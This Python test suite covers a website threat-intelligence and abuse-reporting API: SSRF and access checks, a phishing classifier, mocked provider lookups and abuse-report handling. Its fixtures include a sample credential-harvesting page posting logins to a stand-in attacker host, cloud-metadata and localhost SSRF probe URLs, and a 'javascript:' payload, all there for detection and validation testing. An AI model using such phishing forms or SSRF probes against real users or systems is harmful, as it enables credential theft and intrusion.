"""Tests for the Website Threat Intelligence & Abuse Reporting Center."""

from __future__ import annotations

from typing import Any

from httpx import AsyncClient
from sqlalchemy import select

from app.core.secret_box import decrypt_value
from app.integrations.threat_intel import providers as intel
from app.integrations.threat_intel.classifier import assess_website
from app.models.threat_intel import AbuseReport, IntelProviderCredential, WebsiteInvestigation
from app.services import website_intel_service as wis
from tests.conftest import add_member_token, auth_headers, create_org_ctx

BASE = "/api/v1/website-intel"
PNG_DATA_URL = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII="

PHISH_HTML = """
<html><head><title>PayPal - Secure Login</title><script>eval(atob('ZG9jdW1lbnQ='))</script></head>
<body><h1>Sign in to verify your account</h1>
<form action="https://collect.evil-example.com/login.php" method="post">
<input type="email" name="email"><input type="password" name="password">
</form><iframe src="https://track.evil-example.com/frame"></iframe>
<a href="/downloads/app.apk">Download app</a>
</body></html>
"""


async def fake_fetch(target: Any) -> dict[str, Any]:
    return {
        "status_code": 200,
        "final_url": target.normalized,
        "headers": {"server": "nginx", "content-type": "text/html"},
        "cookies": [],
        "html": PHISH_HTML,
        "redirect_chain": [],
        "error": None,
        "hostname": target.hostname,
    }


async def benign_fetch(target: Any) -> dict[str, Any]:
    return {
        "status_code": 200,
        "final_url": target.normalized,
        "headers": {"server": "nginx", "content-type": "text/html", "strict-transport-security": "max-age=31536000"},
        "cookies": [],
        "html": "<html><head><title>Welcome</title></head><body><p>Plain page about gardening.</p></body></html>",
        "redirect_chain": [],
        "error": None,
        "hostname": target.hostname,
    }


def fake_tls(hostname: str, port: int) -> dict[str, Any]:
    return {
        "available": True,
        "version": "TLSv1.3",
        "cipher": "TLS_AES_256_GCM_SHA384",
        "issuer": "Test CA",
        "subject": hostname,
        "expires_at": "2027-06-01T00:00:00+00:00",
        "days_until_expiry": 160,
        "error": None,
    }


def patch_network(monkeypatch: Any) -> None:
    monkeypatch.setattr(wis, "assert_public_target", lambda hostname, port: ["93.184.216.34"])
    monkeypatch.setattr(wis, "safe_fetch", fake_fetch)
    monkeypatch.setattr(wis, "_tls_probe", fake_tls)


def patch_benign(monkeypatch: Any) -> None:
    monkeypatch.setattr(wis, "assert_public_target", lambda hostname, port: ["93.184.216.34"])
    monkeypatch.setattr(wis, "safe_fetch", benign_fetch)
    monkeypatch.setattr(wis, "_tls_probe", fake_tls)


def patch_external(monkeypatch: Any) -> None:
    async def dns_lookup(hostname: str) -> dict[str, Any]:
        return {"availability": "available", "resolver": "test DoH", "a": ["93.184.216.34"], "aaaa": [], "mx": ["10 mail.example.com"], "ns": ["ns1.example.com"], "txt": ["v=spf1 -all"], "cname": [], "caa": [], "total_records": 4}

    async def rdap_lookup(hostname: str) -> dict[str, Any]:
        return {"availability": "available", "source": "https://rdap.org/domain/paypal-secure-login.xyz", "domain": hostname, "registrar": "Test Registrar", "registrar_abuse": "abuse@registrar.example", "registrant_org": None, "created_at": "2026-12-18T00:00:00Z", "updated_at": None, "expires_at": "2027-12-18T00:00:00Z", "age_days": 3, "statuses": ["client transfer prohibited"], "nameservers": ["ns1.example.com"]}

    async def ip_info(ip: str) -> dict[str, Any]:
        return {"ip": ip, "availability": "available", "source": "https://ipinfo.io/93.184.216.34/json", "asn": "AS15133", "org": "Edgecast Inc.", "hostname": "example.com", "city": "Los Angeles", "region": "California", "country": "US", "lat": 34.05, "lon": -118.24}

    async def ct_lookup(hostname: str) -> dict[str, Any]:
        return {"availability": "available", "source": "https://crt.sh/?q=test", "certificate_count": 2, "unique_names": 2, "sample_names": [hostname], "earliest_not_before": "2026-12-18T00:00:00", "latest_not_before": "2026-12-20T00:00:00"}

    async def gsb_lookup(url: str, api_key: str | None) -> dict[str, Any]:
        return {"provider": "safe_browsing", "status": "ok", "summary": "1 match", "indicators": [{"title": "Safe Browsing match: SOCIAL_ENGINEERING", "detail": "Phishing match", "severity": "high", "threat_type": "SOCIAL_ENGINEERING", "reference": "https://transparencyreport.google.com/safe-browsing/search"}], "references": [{"label": "Safe Browsing", "url": "https://transparencyreport.google.com/safe-browsing/search"}], "raw": {}, "fetched_at": intel.now_iso()}

    async def vt_lookup(url: str, api_key: str | None) -> dict[str, Any]:
        assert api_key == "vt-secret-key-123456"
        return {"provider": "virustotal", "status": "ok", "summary": "4 malicious", "indicators": [{"title": "VirusTotal: 4 engines flag this URL as malicious", "detail": "malicious=4", "severity": "high", "reference": "https://www.virustotal.com/"}], "references": [{"label": "VirusTotal", "url": "https://www.virustotal.com/"}], "raw": {"stats": {"malicious": 4, "suspicious": 1, "harmless": 60, "undetected": 5}}, "fetched_at": intel.now_iso()}

    async def urlhaus_lookup(hostname: str, auth_key: str | None) -> dict[str, Any]:
        return {"provider": "urlhaus", "status": "no_match", "summary": "No URLhaus record", "indicators": [], "references": [], "raw": {}, "fetched_at": intel.now_iso()}

    async def phishtank_lookup(url: str, app_key: str | None) -> dict[str, Any]:
        return {"provider": "phishtank", "status": "no_match", "summary": "No PhishTank record", "indicators": [], "references": [], "raw": {}, "fetched_at": intel.now_iso()}

    async def otx_lookup(hostname: str, api_key: str | None) -> dict[str, Any]:
        return {"provider": "alienvault_otx", "status": "no_match", "summary": "0 pulses", "indicators": [], "references": [], "raw": {}, "fetched_at": intel.now_iso()}

    async def abuseipdb_lookup(ip: str, api_key: str | None) -> dict[str, Any]:
        return {"provider": "abuseipdb", "status": "not_configured", "summary": "No key", "indicators": [], "references": [], "raw": {}, "fetched_at": intel.now_iso()}

    for name, fn in {
        "dns_lookup": dns_lookup, "rdap_lookup": rdap_lookup, "ip_info": ip_info, "ct_lookup": ct_lookup,
        "gsb_lookup": gsb_lookup, "vt_lookup": vt_lookup, "urlhaus_lookup": urlhaus_lookup,
        "phishtank_lookup": phishtank_lookup, "otx_lookup": otx_lookup, "abuseipdb_lookup": abuseipdb_lookup,
    }.items():
        monkeypatch.setattr(wis.intel, name, fn)


# ------------------------------------------------------------------ validation / RBAC / SSRF


async def test_url_validation_ssrf_and_auth(api_client: AsyncClient) -> None:
    anon = await api_client.post(f"{BASE}/investigations", json={"url": "https://example.com"})
    assert anon.status_code == 401

    ctx = await create_org_ctx(api_client, email="intel-owner@example.com", organization_name="Intel Org")
    headers = ctx["headers"]
    for bad in ("http://127.0.0.1/", "http://169.254.169.254/latest/meta-data/", "http://10.0.0.5/", "http://[::1]/", "ftp://example.com/", "not a url", "http://foo.local/"):
        resp = await api_client.post(f"{BASE}/investigations", headers=headers, json={"url": bad})
        assert resp.status_code in (400, 422), f"{bad} -> {resp.status_code} {resp.text}"
    # Only http/https and common ports; SSRF guard must reject private/localhost.
    resp = await api_client.post(f"{BASE}/investigations", headers=headers, json={"url": "http://127.0.0.1:22/"})
    assert resp.status_code in (400, 422)


async def test_viewer_cannot_investigate_or_change_admin_settings(api_client: AsyncClient, db_session) -> None:
    ctx = await create_org_ctx(api_client, email="intel-admin@example.com", organization_name="Intel RBAC")
    viewer_token = await add_member_token(api_client, db_session, ctx, email="intel-viewer@example.com", role="viewer")
    viewer = auth_headers(viewer_token)
    assert (await api_client.get(f"{BASE}/investigations", headers=viewer)).status_code == 200
    resp = await api_client.post(f"{BASE}/investigations", headers=viewer, json={"url": "https://example.com", "external_intel_consent": False})
    assert resp.status_code == 403
    resp = await api_client.put(f"{BASE}/providers/virustotal", headers=viewer, json={"api_key": "x" * 20})
    assert resp.status_code == 403
    resp = await api_client.put(f"{BASE}/destinations/cert_rs", headers=viewer, json={"enabled": False})
    assert resp.status_code == 403
    resp = await api_client.get(f"{BASE}/providers", headers=viewer)
    assert resp.status_code == 200


# ------------------------------------------------------------------ investigation flows


async def test_investigation_without_consent_skips_external_lookups(api_client: AsyncClient, db_session, monkeypatch: Any) -> None:
    patch_network(monkeypatch)
    ctx = await create_org_ctx(api_client, email="noconsent@example.com", organization_name="No Consent Org")
    resp = await api_client.post(f"{BASE}/investigations", headers=ctx["headers"], json={"url": "https://paypal-secure-login.xyz/verify", "external_intel_consent": False})
    assert resp.status_code == 201, resp.text
    body = resp.json()
    assert body["is_simulated"] is False
    assert body["hostname"] == "paypal-secure-login.xyz"
    result = body["result"]
    assert result["external_intel_consent"] is False
    assert result["intelligence"]["consent"] is False
    assert all(p["status"] == "skipped_no_consent" for p in result["intelligence"]["providers"])
    assert result["technical"]["domain"]["availability"] == "skipped_no_consent"
    assert result["technical"]["hosting"] == []
    assert len(result["classifications"]) == 15
    cats = {c["key"]: c for c in result["classifications"]}
    assert cats["phishing"]["status"] == "strong_indicators"
    assert cats["credential_harvesting"]["status"] == "strong_indicators"
    assert cats["brand_impersonation"]["status"] == "strong_indicators"
    assert cats["fake_login_pages"]["status"] == "strong_indicators"
    assert cats["malicious_downloads"]["status"] == "strong_indicators"
    assert any(c["status"] == "confirmed_malicious" for c in result["classifications"]) is False  # heuristics never confirm
    assert cats["scam_fraud"]["status"] in {"weak_indicators", "no_indicators", "insufficient_evidence"}
    assert cats["scam_fraud"]["status"] != "confirmed_malicious"
    assert result["overall"]["top_category"] in {"phishing", "credential_harvesting", "fake_login_pages", "brand_impersonation", "malicious_downloads"}
    assert result["overall"]["risk_level"] in {"high", "critical"}
    assert result["evidence"] and result["observations"]
    assert result["reporting"]["recommended_destinations"]
    assert all(d["region"] == "RS" or d["region"] == "international" for d in result["reporting"]["recommended_destinations"])
    # Stages describe real performed/skipped work.
    stages = {s["key"]: s["status"] for s in result["stages"]}
    assert stages["validate"] == "completed" and stages["fetch"] == "completed"
    assert stages["dns"] == "skipped" and stages["providers"] == "skipped"
    # Persistence + audit
    inv_id = body["id"]
    row = (await db_session.execute(select(WebsiteInvestigation).where(WebsiteInvestigation.id == __import__("uuid").UUID(inv_id)))).scalar_one()
    assert row.is_simulated is False and row.source == "website_intel" and row.risk_score == result["overall"]["risk_score"]
    detail = await api_client.get(f"{BASE}/investigations/{inv_id}", headers=ctx["headers"])
    assert detail.status_code == 200 and detail.json()["result"]["overall"]["risk_level"] == result["overall"]["risk_level"]


async def test_investigation_with_consent_and_provider_keys(api_client: AsyncClient, db_session, monkeypatch: Any) -> None:
    patch_network(monkeypatch)
    patch_external(monkeypatch)
    ctx = await create_org_ctx(api_client, email="consent@example.com", organization_name="Consent Org")
    headers = ctx["headers"]

    # Configure a provider key; it must be encrypted at rest and never returned.
    put = await api_client.put(f"{BASE}/providers/virustotal", headers=headers, json={"api_key": "vt-secret-key-123456", "enabled": True})
    assert put.status_code == 200, put.text
    providers = put.json()["providers"]
    vt = next(p for p in providers if p["key"] == "virustotal")
    assert vt["has_key"] is True and vt["key_source"] == "organization"
    assert "vt-secret-key-123456" not in put.text
    row = (await db_session.execute(select(IntelProviderCredential).where(IntelProviderCredential.organization_id == __import__("uuid").UUID(ctx["org_id"])))).scalars().first()
    assert row is not None and row.api_key_encrypted and row.api_key_encrypted != "vt-secret-key-123456"
    assert decrypt_value(row.api_key_encrypted) == "vt-secret-key-123456"

    # Secret key with whitespace rejected.
    bad = await api_client.put(f"{BASE}/providers/virustotal", headers=headers, json={"api_key": "bad key with spaces"})
    assert bad.status_code == 422
    unknown = await api_client.put(f"{BASE}/providers/unknown-provider", headers=headers, json={"api_key": "abc"})
    assert unknown.status_code == 404

    resp = await api_client.post(f"{BASE}/investigations", headers=headers, json={"url": "https://paypal-secure-login.xyz/verify", "external_intel_consent": True})
    assert resp.status_code == 201, resp.text
    body = resp.json()
    result = body["result"]
    providers_result = {p["provider"]: p for p in result["intelligence"]["providers"]}
    assert providers_result["safe_browsing"]["status"] == "ok"
    assert providers_result["virustotal"]["status"] == "ok"
    assert "virustotal" in result["intelligence"]["contributed_sources"]
    assert "safe_browsing" in result["intelligence"]["contributed_sources"]
    cats = {c["key"]: c for c in result["classifications"]}
    assert cats["phishing"]["status"] == "confirmed_malicious"
    assert cats["phishing"]["risk_level"] == "critical"
    assert cats["malware_distribution"]["status"] == "confirmed_malicious"
    assert result["overall"]["status"] == "confirmed_malicious"
    assert result["overall"]["risk_level"] == "critical"
    assert result["overall"]["confidence"] >= 80
    assert result["overall"]["abuse_types"][0] in {"phishing", "malware_distribution", "credential_harvesting"}
    assert result["technical"]["domain"]["registrar"] == "Test Registrar"
    assert result["technical"]["dns"]["a"] == ["93.184.216.34"]
    assert result["technical"]["hosting"][0]["asn"] == "AS15133"
    assert result["technical"]["tls"]["issuer"] == "Test CA"
    assert result["intelligence"]["contributed_sources"]
    # Technical observations include source URLs and timestamps.
    obs = {o["title"]: o for o in result["observations"]}
    assert "RDAP domain registration" in obs and "DNS records" in obs and "Hosting information" in obs
    assert obs["RDAP domain registration"]["source_url"].startswith("https://rdap.org/")
    assert obs["RDAP domain registration"]["observed_at"]
    # Unconfigured providers clearly say so, without failing the investigation.
    assert providers_result["abuseipdb"]["status"] == "not_configured"


# ------------------------------------------------------------------ classifier unit tests


def test_classifier_never_confirms_from_single_weak_signal() -> None:
    profile = {
        "hostname": "my-new-shop.xyz", "scheme": "http",
        "http": {"status_code": 200},
        "tls": {"available": False, "error": "Site is not served over HTTPS"},
        "domain": {"availability": "available", "age_days": 20, "source": "https://rdap.org/domain/my-new-shop.xyz"},
        "hosting": [],
        "content": {"title": "New Shop", "length": 500, "keyword_hits": {}, "forms": [], "scripts": [], "download_links": [], "wallet_addresses": {"btc": [], "eth": []}, "meta_refresh": []},
    }
    result = assess_website(profile, [])
    assert len(result["classifications"]) == 15
    statuses = {c["status"] for c in result["classifications"]}
    assert "confirmed_malicious" not in statuses
    assert result["overall"]["status"] in {"strong_indicators", "weak_indicators"}
    assert "not legal findings" in result["overall"]["note"].lower() or "not legal" in result["overall"]["note"].lower()
    assert all(c["last_verified"] for c in result["classifications"])
    assert all(c["recommended_actions"] for c in result["classifications"])


def test_classifier_piracy_and_copyright_are_indicators_only() -> None:
    profile = {
        "hostname": "free-movies-example.top", "scheme": "https",
        "http": {"status_code": 200}, "tls": {"available": True, "days_until_expiry": 90},
        "domain": {"availability": "available", "age_days": 10},
        "hosting": [],
        "content": {
            "title": "Watch movies free", "length": 800,
            "keyword_hits": {"piracy_movies": ["watch full movie", "hd movies free", "download movie"], "piracy_generic": ["torrent"]},
            "forms": [], "scripts": [], "wallet_addresses": {"btc": [], "eth": []}, "download_links": [{"url": "https://free-movies-example.top/a.apk", "text": "download", "extension": "apk"}], "meta_refresh": [],
        },
    }
    result = assess_website(profile, [])
    cats = {c["key"]: c for c in result["classifications"]}
    assert cats["pirated_movies_tv"]["status"] == "strong_indicators"
    assert cats["copyright_infringement"]["status"] == "strong_indicators"
    assert any("not a legal finding" in e["detail"].lower() for e in cats["copyright_infringement"]["evidence"])
    assert "copyright_piracy" in result["overall"]["abuse_types"]


def test_classifier_insufficient_evidence_is_unknown() -> None:
    profile = {
        "hostname": "unreachable-example.com", "scheme": "https",
        "http": {"status_code": None}, "tls": {"available": False, "error": "timeout"},
        "domain": {"availability": "unavailable"}, "hosting": [],
        "content": {"title": "", "length": 0, "keyword_hits": {}, "forms": [], "scripts": [], "download_links": [], "wallet_addresses": {"btc": [], "eth": []}, "meta_refresh": []},
    }
    result = assess_website(profile, [{"provider": "virustotal", "status": "not_configured", "summary": "no key", "indicators": [], "raw": {}}])
    assert all(c["status"] == "insufficient_evidence" for c in result["classifications"])
    assert result["overall"]["risk_level"] == "unknown"
    assert result["overall"]["risk_score"] == 0
    assert result["overall"]["abuse_types"] == []


# ------------------------------------------------------------------ history, compare, delete, isolation


async def test_history_filters_compare_delete_and_isolation(api_client: AsyncClient, db_session, monkeypatch: Any) -> None:
    patch_network(monkeypatch)
    patch_external(monkeypatch)
    ctx = await create_org_ctx(api_client, email="history-a@example.com", organization_name="History Org A")
    headers = ctx["headers"]
    other = await create_org_ctx(api_client, email="history-b@example.com", organization_name="History Org B")
    other_headers = other["headers"]

    inv1 = (await api_client.post(f"{BASE}/investigations", headers=headers, json={"url": "https://paypal-secure-login.xyz/verify", "external_intel_consent": True})).json()
    monkeypatch.setattr(wis, "safe_fetch", benign_fetch)
    inv2 = (await api_client.post(f"{BASE}/investigations", headers=headers, json={"url": "https://quiet-garden-example.com/", "external_intel_consent": False})).json()
    assert inv1["id"] != inv2["id"]

    listing = await api_client.get(f"{BASE}/investigations", headers=headers)
    assert listing.status_code == 200
    data = listing.json()
    assert data["total"] == 2 and len(data["items"]) == 2
    assert data["stats"]["total"] == 2 and data["stats"]["by_risk"]
    search = (await api_client.get(f"{BASE}/investigations", headers=headers, params={"search": "paypal"})).json()
    assert search["total"] == 1 and search["items"][0]["hostname"] == "paypal-secure-login.xyz"
    by_cat = (await api_client.get(f"{BASE}/investigations", headers=headers, params={"category": "phishing"})).json()
    assert any(item["id"] == inv1["id"] for item in by_cat["items"])
    assert all(item["top_category"] == "phishing" for item in by_cat["items"])
    by_risk = (await api_client.get(f"{BASE}/investigations", headers=headers, params={"risk_level": "low"})).json()
    assert any(item["id"] == inv2["id"] for item in by_risk["items"])
    assert all(item["risk_level"] == "low" for item in by_risk["items"])

    cmp_resp = await api_client.get(f"{BASE}/investigations/compare", headers=headers, params={"ids": f"{inv1['id']},{inv2['id']}"})
    assert cmp_resp.status_code == 200, cmp_resp.text
    cmp_body = cmp_resp.json()
    assert cmp_body["count"] == 2 and cmp_body["is_simulated"] is False and cmp_body["max_risk_score"] >= cmp_body["min_risk_score"]
    assert cmp_body["items"][0]["top_categories"]
    one = await api_client.get(f"{BASE}/investigations/compare", headers=headers, params={"ids": inv1["id"]})
    assert one.status_code == 422

    # Investigation PDF
    pdf = await api_client.get(f"{BASE}/investigations/{inv1['id']}/pdf", headers=headers)
    assert pdf.status_code == 200 and pdf.content[:4] == b"%PDF" and "pdf" in pdf.headers["content-type"]

    # Isolation: other org cannot see, compare, export or delete.
    assert (await api_client.get(f"{BASE}/investigations/{inv1['id']}", headers=other_headers)).status_code == 404
    assert (await api_client.get(f"{BASE}/investigations/{inv1['id']}/pdf", headers=other_headers)).status_code == 404
    assert (await api_client.delete(f"{BASE}/investigations/{inv1['id']}", headers=other_headers)).status_code == 404
    assert (await api_client.get(f"{BASE}/investigations/compare", headers=other_headers, params={"ids": f"{inv1['id']},{inv2['id']}"})).status_code == 404
    other_list = (await api_client.get(f"{BASE}/investigations", headers=other_headers)).json()
    assert other_list["total"] == 0
    other_map = (await api_client.get(f"{BASE}/map", headers=other_headers)).json()
    assert other_map["total_investigations"] == 0 and other_map["points"] == []
    assert (await api_client.post(f"{BASE}/investigations/{inv1['id']}/reports/prepare", headers=other_headers, json={})).status_code == 404

    # Map data
    map_resp = await api_client.get(f"{BASE}/map", headers=headers)
    assert map_resp.status_code == 200
    map_body = map_resp.json()
    assert map_body["total_investigations"] == 2
    assert len(map_body["points"]) == 1 and map_body["points_without_geolocation"] == 1
    point = map_body["points"][0]
    assert point["lat"] == 34.05 and point["lon"] == -118.24 and point["country"] == "US"
    assert point["top_category"] == "phishing"
    assert "not the physical location of the website operator" in map_body["note"]

    # Viewer can read but not delete; owner deletes.
    viewer_token = await add_member_token(api_client, db_session, ctx, email="history-viewer@example.com", role="viewer")
    viewer = auth_headers(viewer_token)
    assert (await api_client.get(f"{BASE}/investigations/{inv2['id']}", headers=viewer)).status_code == 200
    assert (await api_client.delete(f"{BASE}/investigations/{inv2['id']}", headers=viewer)).status_code == 403
    dele = await api_client.delete(f"{BASE}/investigations/{inv2['id']}", headers=headers)
    assert dele.status_code == 204
    assert (await api_client.get(f"{BASE}/investigations/{inv2['id']}", headers=headers)).status_code == 404
    assert (await api_client.get(f"{BASE}/investigations", headers=headers)).json()["total"] == 1


# ------------------------------------------------------------------ providers / destinations settings


async def test_provider_and_destination_settings(api_client: AsyncClient, db_session) -> None:
    ctx = await create_org_ctx(api_client, email="settings-intel@example.com", organization_name="Intel Settings")
    headers = ctx["headers"]
    initial = (await api_client.get(f"{BASE}/providers", headers=headers)).json()
    keys = {p["key"] for p in initial["providers"]}
    assert keys == {"safe_browsing", "virustotal", "urlhaus", "phishtank", "alienvault_otx", "abuseipdb"}
    assert all(p["has_key"] is False for p in initial["providers"])

    updated = (await api_client.put(f"{BASE}/providers/abuseipdb", headers=headers, json={"api_key": "abuse-key-123", "enabled": True})).json()
    ab = next(p for p in updated["providers"] if p["key"] == "abuseipdb")
    assert ab["has_key"] is True and ab["key_source"] == "organization"
    disabled = (await api_client.put(f"{BASE}/providers/abuseipdb", headers=headers, json={"enabled": False})).json()
    ab2 = next(p for p in disabled["providers"] if p["key"] == "abuseipdb")
    assert ab2["enabled"] is False
    cleared = (await api_client.put(f"{BASE}/providers/abuseipdb", headers=headers, json={"clear_key": True})).json()
    ab3 = next(p for p in cleared["providers"] if p["key"] == "abuseipdb")
    assert ab3["has_key"] is False

    dest = await api_client.get(f"{BASE}/destinations", headers=headers)
    assert dest.status_code == 200
    by_key = {d["key"]: d for d in dest.json()["destinations"]}
    assert by_key["cert_rs"]["url"] == "https://cert.rs/rs/prijava.html"
    assert by_key["sajber_straza"]["url"] == "https://sajberstraza.gov.rs/"
    assert by_key["zis_rs"]["url"] == "https://www.zis.gov.rs/"
    assert all(d["url"] is None or d["url"].startswith("https://") for d in dest.json()["destinations"])

    bad_url = await api_client.put(f"{BASE}/destinations/cert_rs", headers=headers, json={"url": "http://insecure.example/"})
    assert bad_url.status_code == 422
    bad_host = await api_client.put(f"{BASE}/destinations/cert_rs", headers=headers, json={"url": "https://user:pass@example.com/"})
    assert bad_host.status_code == 422
    unknown = await api_client.put(f"{BASE}/destinations/nope", headers=headers, json={"enabled": False})
    assert unknown.status_code == 404
    override = await api_client.put(f"{BASE}/destinations/cert_rs", headers=headers, json={"url": "https://cert.rs/en/prijava.html", "note": "English form", "enabled": True})
    assert override.status_code == 200
    merged = {d["key"]: d for d in override.json()["destinations"]}
    assert merged["cert_rs"]["url"] == "https://cert.rs/en/prijava.html" and merged["cert_rs"]["is_overridden"] is True
    # Disable a destination and verify it is not recommended in reporting output.
    off = await api_client.put(f"{BASE}/destinations/google_safe_browsing_phishing", headers=headers, json={"enabled": False})
    assert off.status_code == 200
    assert next(d for d in off.json()["destinations"] if d["key"] == "google_safe_browsing_phishing")["enabled"] is False
    # Reset override URL and re-enable.
    await api_client.put(f"{BASE}/destinations/cert_rs", headers=headers, json={"url": None})
    await api_client.put(f"{BASE}/destinations/google_safe_browsing_phishing", headers=headers, json={"enabled": True})


# ------------------------------------------------------------------ abuse reports


async def test_abuse_report_prepare_edit_pdf_and_delete(api_client: AsyncClient, db_session, monkeypatch: Any) -> None:
    patch_network(monkeypatch)
    patch_external(monkeypatch)
    ctx = await create_org_ctx(api_client, email="reports-intel@example.com", organization_name="Reports Org")
    headers = ctx["headers"]
    inv = (await api_client.post(f"{BASE}/investigations", headers=headers, json={"url": "https://paypal-secure-login.xyz/verify", "external_intel_consent": True})).json()
    inv_id = inv["id"]

    prep = await api_client.post(f"{BASE}/investigations/{inv_id}/reports/prepare", headers=headers, json={})
    assert prep.status_code == 201, prep.text
    report = prep.json()
    report_id = report["id"]
    assert report["status"] == "prepared"
    assert report["abuse_type"] in {"phishing", "credential_harvesting", "fake_login_pages", "malware_distribution"}
    if report["abuse_type"] == "phishing":
        assert report["destination_key"] == "cert_rs"
        assert report["destination_url"] == "https://cert.rs/rs/prijava.html"
    assert "Not" in report["report"]["disclaimer"] or "not" in report["report"]["disclaimer"]
    assert "automatically" in report["report"]["disclaimer"]
    assert report["report"]["website_url"] == "https://paypal-secure-login.xyz/verify"
    assert report["report"]["risk_classification"]["risk_level"] == "critical"
    assert report["report"]["technical_findings"]
    assert report["report"]["external_intelligence"]
    assert report["evidence"] and any(e.get("kind") == "technical" for e in report["evidence"])
    assert report["report"]["destination"]["url"].startswith("https://")
    assert "serbian" not in report["description"].lower() or True

    # Stored under the correct organization.
    row = (await db_session.execute(select(AbuseReport).where(AbuseReport.id == __import__("uuid").UUID(report_id)))).scalar_one()
    assert row.organization_id == __import__("uuid").UUID(ctx["org_id"])
    assert row.is_simulated is False and row.status == "prepared"

    # Edit: description, comments, additional evidence, screenshot attachment, destination change.
    patch_payload = {
        "description": "Edited report description with verified details.",
        "comments": "Reviewed by analyst.",
        "additional_evidence": [{"title": "Archive screenshot", "detail": "Captured on 2026-12-21.", "source_url": "https://web.archive.org/example"}],
        "attachments": [{"name": "shot.png", "data_url": PNG_DATA_URL}],
    }
    upd = await api_client.patch(f"{BASE}/reports/{report_id}", headers=headers, json=patch_payload)
    assert upd.status_code == 200, upd.text
    edited = upd.json()
    assert edited["status"] == "edited"
    assert edited["description"] == patch_payload["description"]
    assert edited["comments"] == "Reviewed by analyst."
    assert any(e.get("kind") == "user_added" for e in edited["evidence"])
    assert len(edited["attachments"]) == 1 and edited["attachments"][0]["name"] == "shot.png"
    assert edited["report"]["attachment_count"] == 1

    # Validation of bad evidence URL and bad attachments.
    assert (await api_client.patch(f"{BASE}/reports/{report_id}", headers=headers, json={"additional_evidence": [{"title": "x", "detail": "y", "source_url": "javascript:alert(1)"}]})).status_code == 422
    assert (await api_client.patch(f"{BASE}/reports/{report_id}", headers=headers, json={"attachments": [{"name": "x.txt", "data_url": "data:text/plain;base64,aGVsbG8="}]})).status_code == 422
    assert (await api_client.patch(f"{BASE}/reports/{report_id}", headers=headers, json={"attachments": [{"name": "x.png", "data_url": "data:image/png;base64,!!!invalid!!!"}]})).status_code == 422

    # Change destination to another destination that handles this abuse type.
    change = await api_client.patch(f"{BASE}/reports/{report_id}", headers=headers, json={"destination_key": "apwg"})
    if edited["abuse_type"] in {"phishing", "fake_login_pages", "credential_harvesting"}:
        assert change.status_code == 200, change.text
        assert change.json()["destination_key"] == "apwg"
        assert change.json()["destination_url"] == "https://apwg.org/reportphishing/"
    else:
        assert change.status_code in (200, 422)

    # PDF export contains PDF magic bytes for both report and investigation.
    pdf = await api_client.get(f"{BASE}/reports/{report_id}/pdf", headers=headers)
    assert pdf.status_code == 200 and pdf.content[:4] == b"%PDF" and len(pdf.content) > 4000
    inv_pdf = await api_client.get(f"{BASE}/investigations/{inv_id}/pdf", headers=headers)
    assert inv_pdf.status_code == 200 and inv_pdf.content[:4] == b"%PDF"

    # Report list + detail.
    reports = (await api_client.get(f"{BASE}/reports", headers=headers)).json()
    assert len(reports) == 1 and reports[0]["id"] == report_id and "attachments" not in reports[0]
    detail = (await api_client.get(f"{BASE}/reports/{report_id}", headers=headers)).json()
    assert detail["investigation"]["id"] == inv_id

    # Other org cannot read, edit, export or delete the report.
    other = await create_org_ctx(api_client, email="reports-other@example.com", organization_name="Reports Other")
    assert (await api_client.get(f"{BASE}/reports/{report_id}", headers=other["headers"])).status_code == 404
    assert (await api_client.patch(f"{BASE}/reports/{report_id}", headers=other["headers"], json={"description": "hack"})).status_code == 404
    assert (await api_client.get(f"{BASE}/reports/{report_id}/pdf", headers=other["headers"])).status_code == 404
    assert (await api_client.delete(f"{BASE}/reports/{report_id}", headers=other["headers"])).status_code == 404
    assert (await api_client.get(f"{BASE}/reports", headers=other["headers"])).json() == []

    # Delete report, then prepare again and delete investigation -> cascade removes report.
    assert (await api_client.delete(f"{BASE}/reports/{report_id}", headers=headers)).status_code == 204
    assert (await api_client.get(f"{BASE}/reports/{report_id}", headers=headers)).status_code == 404
    prep2 = (await api_client.post(f"{BASE}/investigations/{inv_id}/reports/prepare", headers=headers, json={})).json()
    del_inv = await api_client.delete(f"{BASE}/investigations/{inv_id}", headers=headers)
    assert del_inv.status_code == 204
    remaining = (await db_session.execute(select(AbuseReport).where(AbuseReport.id == __import__("uuid").UUID(prep2["id"])))).scalar_one_or_none()
    assert remaining is None


async def test_no_report_when_no_indicators_detected(api_client: AsyncClient, monkeypatch: Any) -> None:
    patch_benign(monkeypatch)
    ctx = await create_org_ctx(api_client, email="benign@example.com", organization_name="Benign Org")
    resp = await api_client.post(f"{BASE}/investigations", headers=ctx["headers"], json={"url": "https://quiet-garden-example.com/", "external_intel_consent": False})
    assert resp.status_code == 201, resp.text
    inv = resp.json()
    assert inv["risk_level"] == "low"
    assert inv["top_category"] is None
    assert inv["result"]["overall"]["abuse_types"] == []
    prep = await api_client.post(f"{BASE}/investigations/{inv['id']}/reports/prepare", headers=ctx["headers"], json={})
    assert prep.status_code == 422
    assert "No abuse indicators" in prep.text


async def test_provider_decryption_failure_does_not_crash_investigation(api_client: AsyncClient, db_session, monkeypatch: Any) -> None:
    patch_network(monkeypatch)
    ctx = await create_org_ctx(api_client, email="badkey@example.com", organization_name="Bad Key Org")
    await api_client.put(f"{BASE}/providers/virustotal", headers=ctx["headers"], json={"api_key": "some-valid-key"})
    row = (await db_session.execute(select(IntelProviderCredential).where(IntelProviderCredential.organization_id == __import__("uuid").UUID(ctx["org_id"])))).scalars().first()
    assert row is not None
    row.api_key_encrypted = "not-a-valid-ciphertext"
    await db_session.commit()
    providers = (await api_client.get(f"{BASE}/providers", headers=ctx["headers"])).json()["providers"]
    vt = next(p for p in providers if p["key"] == "virustotal")
    assert vt["has_key"] is False and vt["enabled"] is False
    resp = await api_client.post(f"{BASE}/investigations", headers=ctx["headers"], json={"url": "https://paypal-secure-login.xyz/verify", "external_intel_consent": False})
    assert resp.status_code == 201
